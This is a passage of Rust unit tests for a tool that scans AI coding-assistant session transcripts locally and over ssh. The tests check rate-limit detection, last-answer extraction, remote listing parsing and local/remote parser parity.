        assert!(of(format!("{hit}{}{SYNTHETIC}{sub}{err}", user_line("go on", "/w"))).is_some());
        assert_eq!(of(format!("{hit}{ANSWER}")), None);
        // Broken off by the network, and not by a limit; over with the next answer.
        assert!(broke_off(format!("{ANSWER}{err}{}{sub}", user_line("go on", "/w")).as_bytes()));
        assert!(!broke_off(format!("{err}{ANSWER}").as_bytes()) && !broke_off(hit.as_bytes()) && !broke_off(b""));
        // A subagent's limit is not the conversation's, and a text about limits is none.
        assert_eq!(of(format!("{ANSWER}{}", hit.replace("\"isSidechain\":false", "\"isSidechain\":true"))), None);
        assert_eq!(of(ANSWER.to_string()), None);
        // Without a time, and cut by the start of the tail.
        let bare = "{\"type\":\"assistant\",\"error\":\"rate_limit\",\"timestamp\":\"2026-12-12T00:43:51Z\",\"message\":{\"content\":[]}}";
        let l = of(bare.to_string()).unwrap();
        assert_eq!((l.label.as_str(), l.resets_at_ms), ("usage limit", None));
        assert_eq!(limit_of(&hit.as_bytes()[5..]), None);
    }

    #[test]
    fn the_last_answer_counts_while_nothing_came_after_it() {
        let part = |uuid: &str, message: &str, part: Value| {
            serde_json::json!({ "type": "assistant", "uuid": uuid, "timestamp": "2026-12-12T00:43:51.120Z", "isSidechain": false, "message": { "id": message, "model": "m", "content": [part] } }).to_string() + "\n"
        };
        let text = |uuid: &str, message: &str, t: &str| part(uuid, message, serde_json::json!({ "type": "text", "text": t }));
        let of = |s: String| answer_of(s.as_bytes()).map(|a| (a.id, a.text));
        let is = |id: &str, t: &str| Some((id.to_string(), t.to_string()));
        let (you, note) = (user_line("go on", "/w"), "{\"type\":\"ai-title\",\"title\":\"x\"}\n");
        let tool = part("t", "m2", serde_json::json!({ "type": "tool_use", "name": "Bash", "input": {} }));
        let think = part("h", "m2", serde_json::json!({ "type": "thinking", "thinking": "Shall I?" }));
        let ends = text("b", "m2", "Shall I?");

        let a = answer_of(format!("{you}{}{you}{ends}", text("a", "m1", "Old.")).as_bytes()).unwrap();
        assert_eq!((a.id.as_str(), a.at_ms, a.text.as_str()), ("b", 1_797_036_231_120, "Shall I?"));
        assert_eq!(of(format!("{you}{ends}{note}")), is("b", "Shall I?"), "a title is none of the conversation");
        assert_eq!(of(format!("{you}{think}{ends}")), is("b", "Shall I?"));
        assert_eq!(of(format!("{you}{}{ends}", text("a", "m2", "Done."))), is("b", "Done.\n\nShall I?"), "one answer in two parts");
        assert_eq!(of(format!("{you}{}{ends}", text("a", "m1", "Before."))), is("b", "Shall I?"), "another answer");
        assert_eq!(of(format!("{you}{ends}{think}")), is("h", "Shall I?"));
        let sub = text("s", "m9", "Sub.").replace("\"isSidechain\":false", "\"isSidechain\":true");
        assert_eq!(of(format!("{you}{ends}{sub}")), is("b", "Shall I?"));

        for (after, why) in [(&you, "the person wrote"), (&tool, "it uses a tool"), (&SYNTHETIC.to_string(), "a placeholder")] {
            assert_eq!(of(format!("{you}{ends}{after}")), None, "{why}");
        }
        let err = ends.replacen('{', "{\"isApiErrorMessage\":true,", 1);
        assert_eq!((of(format!("{you}{err}")), of(format!("{you}{think}")), of(String::new())), (None, None, None));
        // Cut by the start of the tail, and a last line that is being written.
        assert_eq!(of(format!("{}{ends}", &you[5..])), is("b", "Shall I?"));
        assert_eq!(answer_of(&ends.as_bytes()[..ends.len() - 9]), None);
    }

    #[test]
    fn a_limit_names_an_account_only_when_certain() {
        let hit = LimitHit { label: "weekly limit".into(), account_wide: true, resets_at_ms: None, hit_at_ms: 1000 };
        let live = |started_ms| LiveEntry {
            profile: 1,
            session_id: ID1.into(),
            cwd: "/w".into(),
            info: LiveInfo { pid: 9, status: "idle".into(), kind: "interactive".into(), name: None, job_id: None, bridge_session_id: None, status_at: None },
            updated_ms: None,
            started_ms,
        };
        let both = ["/a".to_string(), "/b".to_string()];
        let of = |r: &[String], l: Option<LiveEntry>| limit_account(&hit, r, l.as_ref().map(|l| (l, "/b")));
        assert_eq!(of(&both[..1], None).as_deref(), Some("/a"));
        assert_eq!(of(&both, None), None);
        assert_eq!(of(&both, Some(live(Some(900)))).as_deref(), Some("/b"));
        // Continued under b after the limit: b is not the one that hit it.
        assert_eq!(of(&both, Some(live(Some(1100)))), None);
        assert_eq!(of(&both, Some(live(None))), None);
    }

    #[test]
    fn remote_list_parser_cap_and_collapse() {
        let dirs = vec![dir("main", Path::new("/home/u")), dir("personal", Path::new("/home/u"))];
        let mut text = String::from("motd\n@@PROFILE\t0\t/home/u/main/projects\n");
        for i in 0..400u32 {
            text += &format!("@@F 66:{} {} 10 /home/u/main/projects/-p/{:08x}-1111-4111-8111-111111111111.jsonl\n", 1000 + i, 5000 + i, i);
        }
        text += "@@F 66:7 9000 20 /home/u/main/projects/-p/notes.jsonl\n@@F broken line\n";
        text += &format!("@@LIVE\t41\tSat Dec 12 00:43:51 2026\t{{\"sessionId\":\"{ID1}\",\"cwd\":\"/w\",\"procStart\":\"Sat Dec 12 00:43:52 2026\"}}\n");
        text += &format!("@@LIVE\t42\tSat Dec 12 09:00:00 2026\t{{\"sessionId\":\"{ID2}\",\"procStart\":\"Sat Dec 12 00:43:52 2026\"}}\n");
        text += &format!("@@LIVE\t43\t\t{{\"sessionId\":\"{ID3}\"}}\n");
        text += "@@PROFILE\t1\t/home/u/personal/projects\n";
        text += "@@LINK\t/home/u/personal/projects/-p\t/home/u/main/projects/-p\n";
        // The newest of main's files again through the symlinked folder, and a hard link elsewhere.
        text += "@@F 66:1399 5399 10 /home/u/personal/projects/-p/0000018f-1111-4111-8111-111111111111.jsonl\n";
        text += "@@F 66:1398 5398 10 /home/u/personal/projects/-own dir/0000018e-1111-4111-8111-111111111111.jsonl\n";

        let list = parse_remote_list(&text);
        assert_eq!(list.files.len(), 402);
        assert_eq!(list.files[0].mtime_ms, 5_000_000);
        // pid 42's start time differs from the file's: a reused pid.
        assert_eq!(list.live.iter().map(|l| l.info.pid).collect::<Vec<_>>(), [41, 43]);

        let (items, notes) = collapse_remote(&list, &dirs, 300);
        assert_eq!(notes, ["main: 100 older sessions not listed"]);
        assert_eq!(items.len(), 300);
        // Newest first within the profile; the two shared files are one item each.
        let newest = &items[0];
        assert_eq!(newest.session_id, "0000018f-1111-4111-8111-111111111111");
        assert_eq!(newest.reach.iter().map(|r| (r.profile, r.owns)).collect::<Vec<_>>(), [(0, true), (1, false)]);
        assert_eq!(items[1].reach.iter().map(|r| (r.profile, r.owns)).collect::<Vec<_>>(), [(0, true), (1, true)]);
        assert_eq!(items[1].reach[1].path, "/home/u/personal/projects/-own dir/0000018e-1111-4111-8111-111111111111.jsonl");
    }

    fn sh(script: &str, stdin: &str) -> Vec<u8> {
        let mut child = Command::new("sh")
            .arg("-c")
            .arg(script)
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .unwrap();
        child.stdin.take().unwrap().write_all(stdin.as_bytes()).unwrap();
        child.wait_with_output().unwrap().stdout
    }

    #[cfg(unix)]
    #[test]
    fn remote_scripts_give_the_same_rows_as_the_local_scan() {
        let (root, dirs, _here) = fixture("scan-remote");
        let local = local_sessions("local", &dirs);

        // The scripts that run over ssh, run here with sh.
        let list = parse_remote_list(&String::from_utf8_lossy(&sh(&remote_list_script(&dirs), "")));
        assert_eq!(list.files.len(), 7, "{:?}", list.files);
        assert_eq!(list.live.len(), 1);
        let (found, notes) = collapse_remote(&list, &dirs, 300);
        assert!(notes.is_empty());
        assert_eq!(found.len(), 4);

        let input: String = found.iter().map(|f| format!("{}\n", f.reach[0].path)).collect();
        let mut details = parse_remote_detail(&sh(REMOTE_DETAIL, &input));
        assert_eq!(details.len(), 4);
        let items: Vec<Item> = found
            .into_iter()
            .map(|f| {
                let path = f.reach[0].path.clone();
                let remote = remote_parsed(details.remove(&path).unwrap(), folder_of(&path));
                // Title parity: every field the local parser reads from the same file.
                let mut local = parse_at(Path::new(&path));
                local.searched_all = true;
                assert_eq!(remote, local, "{path}");
                Item { reach: f.reach, session_id: f.session_id, mtime_ms: f.mtime_ms, size: f.size, parsed: remote }
            })
            .collect();
        let remote = assemble("local", &dirs, items, list.live);

        let row = |r: &SessionInfo| {
            (
                r.session_id.clone(),
                r.profile_name.clone(),
                r.cwd.clone(),
                r.title.clone(),
                r.transcript_path.clone(),
                r.reachable_from.clone(),
                r.live.as_ref().map(|l| l.pid),
                r.updated_at / 1000,
            )
        };
        let mut a: Vec<_> = local.iter().map(row).collect();
        let mut b: Vec<_> = remote.iter().map(row).collect();
        a.sort();
        b.sort();
        assert_eq!(a, b);
        let _ = fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn remote_detail_titles_match_the_local_parser() {
        let d = temp_dir("parity");
        let folder = d.join("-w-proj");
        let small = folder.join(format!("{ID1}.jsonl"));
        write(
            &small,
            &(String::from("{\"type\":\"user\",\"isMeta\":true,\"message\":{\"content\":\"meta\"},\"cwd\":\"/w/proj/sub\"}\n")
                + &user_line("<local-command-stdout>x</local-command-stdout>", "/w/proj/sub")
                + &user_line("why is the \"gate\" slow?\nsecond line", "/w/proj")
                + "{\"type\":\"custom-title\",\"customTitle\":\"Old name\"}\n"
                + "{\"type\":\"custom-title\",\"customTitle\":\"New \\\"name\\\" \\u00e5\"}\n"
                + "{\"type\":\"last-prompt\",\"lastPrompt\":\"thanks\"}\n"),
        );
        let big = folder.join(format!("{ID2}.jsonl"));
        write(
            &big,
            &(user_line("first prompt in the head", "/w/proj/.docs")
                + "{\"type\":\"ai-title\",\"aiTitle\":\"Only in the head\"}\n"
                + &big_line(400_000)
                + "{\"type\":\"summary\",\"summary\":\"A summary record\",\"leafUuid\":\"x\"}\n"
                + "{\"type\":\"assistant\",\"message\":{\"content\":\"the \\\"summary\\\":\\\"not this\\\"\"},\"cwd\":\"/w/proj\",\"gitBranch\":\"feat/x\"}\n"),
        );
        let input = format!("{}\n{}\n/no/such/file.jsonl\n", small.display(), big.display());
        let mut details = parse_remote_detail(&sh(REMOTE_DETAIL, &input));
        assert_eq!(details.len(), 2);
        for f in [&small, &big] {
            let path = f.text();
            let remote = remote_parsed(details.remove(&path).unwrap(), folder_of(&path));
            let mut local = parse_at(f);
            local.searched_all = true;
            assert_eq!(remote, local, "{path}");
        }
        let p = parse_at(&small);
        assert_eq!(p.cwd.as_deref(), Some("/w/proj"));
        assert_eq!(p.custom_title.as_deref(), Some("New \"name\" å"));
        assert_eq!(p.first_prompt.as_deref(), Some("why is the \"gate\" slow? second line"));
        let p = parse_at(&big);
        assert_eq!(p.cwd.as_deref(), Some("/w/proj"));
        assert_eq!(p.ai_title.as_deref(), Some("Only in the head"));
        assert_eq!(p.summary.as_deref(), Some("A summary record"));
        assert_eq!(p.git_branch.as_deref(), Some("feat/x"));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn scan_notes_are_kept_per_machine_and_source() {
        set_notes("notes-vm", NOTES_LOGINS, vec!["claude not found on notes-vm".into()]);
        set_notes("notes-vm", NOTES_SCAN, vec!["main: 5 older sessions not listed".into()]);
        assert_eq!(scan_notes("notes-vm"), ["main: 5 older sessions not listed", "claude not found on notes-vm"]);
        assert!(scan_notes("notes-other").is_empty());
        set_notes("notes-vm", NOTES_SCAN, Vec::new());
        assert_eq!(scan_notes("notes-vm").len(), 1);
        set_notes("notes-vm", NOTES_LOGINS, Vec::new());
        assert!(scan_notes("notes-vm").is_empty());
    }

    #[test]
    fn a_session_is_gone_only_where_all_could_be_looked_through() {
        let d = std::env::temp_dir().join(format!("tether-gone-{}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        let (one, two) = (d.join("one"), d.join("two"));
        for at in ["one/projects/shop", "two"] {
            fs::create_dir_all(d.join(at)).unwrap();
        }
        fs::write(one.join("projects/shop/a.jsonl"), "").unwrap();
        fs::write(one.join("projects/note.txt"), "").unwrap();
        let gone = |dirs: &[&PathBuf], id: &str| is_gone_from(&dirs.iter().map(|d| (*d).clone()).collect::<Vec<_>>(), id);
        assert!(gone(&[&one, &two], "b") && !gone(&[&one, &two], "a"));
        assert!(!gone(&[], "b") && !gone(&[&one, &d.join("away")], "b"), "its disk may be away");
        #[cfg(unix)]
        {
            use std::os::unix::fs::{symlink, PermissionsExt};
            let may = |at: &Path, mode: u32| fs::set_permissions(at, fs::Permissions::from_mode(mode)).unwrap();
            let shop = one.join("projects/shop");
            may(&shop, 0o000);
            // Who may read everything sees it all the same.
            let blind = fs::read_dir(&shop).is_err();
            assert!(!blind || !gone(&[&one], "b"));
            may(&shop, 0o700);
            symlink(d.join("away"), one.join("projects/far")).unwrap();
            assert!(!gone(&[&one], "b"), "a project that lies on another disk");
            symlink(d.join("away"), two.join("projects")).unwrap();
            assert!(!gone(&[&two], "b"));
        }
        fs::remove_dir_all(&d).unwrap();
    }
}
